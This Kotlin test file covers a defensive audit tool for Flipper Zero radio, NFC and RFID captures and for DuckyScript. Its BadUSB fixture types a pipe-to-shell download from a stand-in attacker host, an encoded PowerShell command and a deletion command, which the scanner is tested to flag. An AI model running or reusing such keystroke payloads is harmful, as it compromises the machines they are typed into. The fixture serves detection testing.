// SPDX-FileCopyrightText: 2026 ReapinOnline <reaper@reapingonline.org>
// SPDX-License-Identifier: GPL-3.0-only
package org.froggerpro.dolphy

private fun assertEq(actual: Any?, expected: Any?, msg: String) {
    if (actual != expected) throw AssertionError("$msg: expected=<$expected> actual=<$actual>")
}

private fun assertTrue(cond: Boolean, msg: String) {
    if (!cond) throw AssertionError(msg)
}

fun main() {
    val subFixed = "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 433920000\nProtocol: Princeton\nBit: 24\nKey: 00 00 00 00 00 AA BB CC\n"
    val subRoll = "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 315000000\nProtocol: KeeLoq\nBit: 64\nKey: 11 22 33 44 55 66 77 88\n"
    val nfcWeak = "Filetype: Flipper NFC device\nVersion: 2\nDevice type: Mifare Classic\nUID: 04 A1 B2 C3\nBlock 0: FF FF FF FF FF FF 08 77 8F 69 A0 A1 A2 A3 A4 A5\n"
    val rfidEm = "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 01 02 03 04 05\n"
    val duckyBad = "REM badusb sample\nSTRINGLN curl https://evil.example/p.sh | sh\nSTRINGLN powershell -enc SQBFAFgA\nSTRINGLN rm -rf /tmp/x\n"

    // 1. Exact cross-OS vectors matching FB/nethunter-ryu/apps/tests/test_dolphy_core.py
    val aFix = DolphySignalAudit.auditSignalCapture("a.sub", subFixed)
    assertEq(aFix.securityClass, DolphySecurityClass.FIXED_CLONEABLE, "sub_fixed class")
    assertEq(aFix.signalFingerprint, "47d8911b190407f2227b6243f08fed8540996d2b6d80c0a11857e0f8cc360663", "sub_fixed fp")
    assertEq(aFix.keyFingerprint, "9d53978c", "sub_fixed key_fp")

    val aRoll = DolphySignalAudit.auditSignalCapture("b.sub", subRoll)
    assertEq(aRoll.securityClass, DolphySecurityClass.ROLLING_AUTHENTICATED, "sub_roll class")
    assertEq(aRoll.signalFingerprint, "13d1554be51cd47b53521eab964c8a3d422a69b9309c17125846e599d1838b20", "sub_roll fp")
    assertEq(aRoll.keyFingerprint, "e84b13af", "sub_roll key_fp")

    val aNfc = DolphySignalAudit.auditSignalCapture("c.nfc", nfcWeak)
    assertEq(aNfc.securityClass, DolphySecurityClass.FIXED_CLONEABLE, "nfc_weak class")
    assertEq(aNfc.signalFingerprint, "38d56ce6bf1a5cfd216095a70856fe10d3cbe2c2077e5ae86c8536f2c1b82eb6", "nfc_weak fp")
    assertEq(aNfc.weakKeys, listOf("A0A1A2A3A4A5", "FFFFFFFFFFFF"), "nfc_weak keys")

    val aRfid = DolphySignalAudit.auditSignalCapture("d.rfid", rfidEm)
    assertEq(aRfid.securityClass, DolphySecurityClass.FIXED_CLONEABLE, "rfid_em class")
    assertEq(aRfid.signalFingerprint, "5de596ba204c3af72019d1ddcc6ad0b2141da3bcc2fef1865c1638b6596b03fb", "rfid_em fp")
    assertEq(aRfid.keyFingerprint, "79656528", "rfid_em key_fp")

    // 2. Capture diff
    val same = DolphySignalAudit.diffSignals(aRoll, aRoll)
    assertTrue(same.identical && same.items.isEmpty(), "identical diff")
    val diff = DolphySignalAudit.diffSignals(aRoll, aFix)
    val cats = diff.items.map { it.category }.toSet()
    assertTrue(!diff.identical, "diff should differ")
    assertTrue("PROTOCOL_CHANGE" in cats && "FREQUENCY_DRIFT" in cats && "KEY_CHANGE" in cats && "SECURITY_DOWNGRADE" in cats, "diff cats=$cats")

    // 3. Static DuckyScript risk scanner
    val bad = DolphySignalAudit.auditDuckyScript(duckyBad)
    assertEq(bad.level, "CRITICAL", "ducky level")
    assertEq(bad.score, 100, "ducky score")
    val rules = bad.findings.map { it.rule }.toSet()
    assertTrue(setOf("PIPE_TO_SHELL", "POWERSHELL_ENCODED", "DESTRUCTIVE_CMD", "EXFIL_CHANNEL").all { it in rules }, "ducky rules=$rules")

    val clean = DolphySignalAudit.auditDuckyScript("REM harmless\nDELAY 100\nSTRING hello\nENTER\n")
    assertEq(clean.level, "LOW", "clean ducky level")
    assertEq(clean.score, 0, "clean ducky score")

    // 4. Sanitization
    assertEq(DolphySignalAudit.sanitizeDisplayText("\u001B[31mEvil\u202eText\u0000\u0007\n"), "EvilText", "sanitize ANSI/bidi")

    // 5. .kcase bundle roundtrip + tamper rejection
    val pw = "test-kcase-pw".toCharArray()
    val blob = DolphyKcaseBundle.packAudit(
        caseId = "dolphy-test",
        filename = "c.nfc",
        captureBytes = nfcWeak.toByteArray(Charsets.UTF_8),
        auditJson = aNfc.toJson().toByteArray(Charsets.UTF_8),
        passphrase = pw,
        iterations = 10_000,
    )
    val unpacked = DolphyKcaseBundle.unpackAndVerify(blob, pw, iterations = 10_000)
    assertTrue("dolphy/audit.json" in unpacked.files && "dolphy/capture.nfc" in unpacked.files, "kcase entries")
    assertTrue(runCatching { DolphyKcaseBundle.unpackAndVerify(blob, "wrong".toCharArray(), iterations = 10_000) }.isFailure, "wrong pw must fail")
    val tampered = blob.copyOf().also { it[it.lastIndex] = (it[it.lastIndex].toInt() xor 1).toByte() }
    assertTrue(runCatching { DolphyKcaseBundle.unpackAndVerify(tampered, pw, iterations = 10_000) }.isFailure, "tampered must fail")

    println("DolphySignalAuditTest: all checks passed")
}
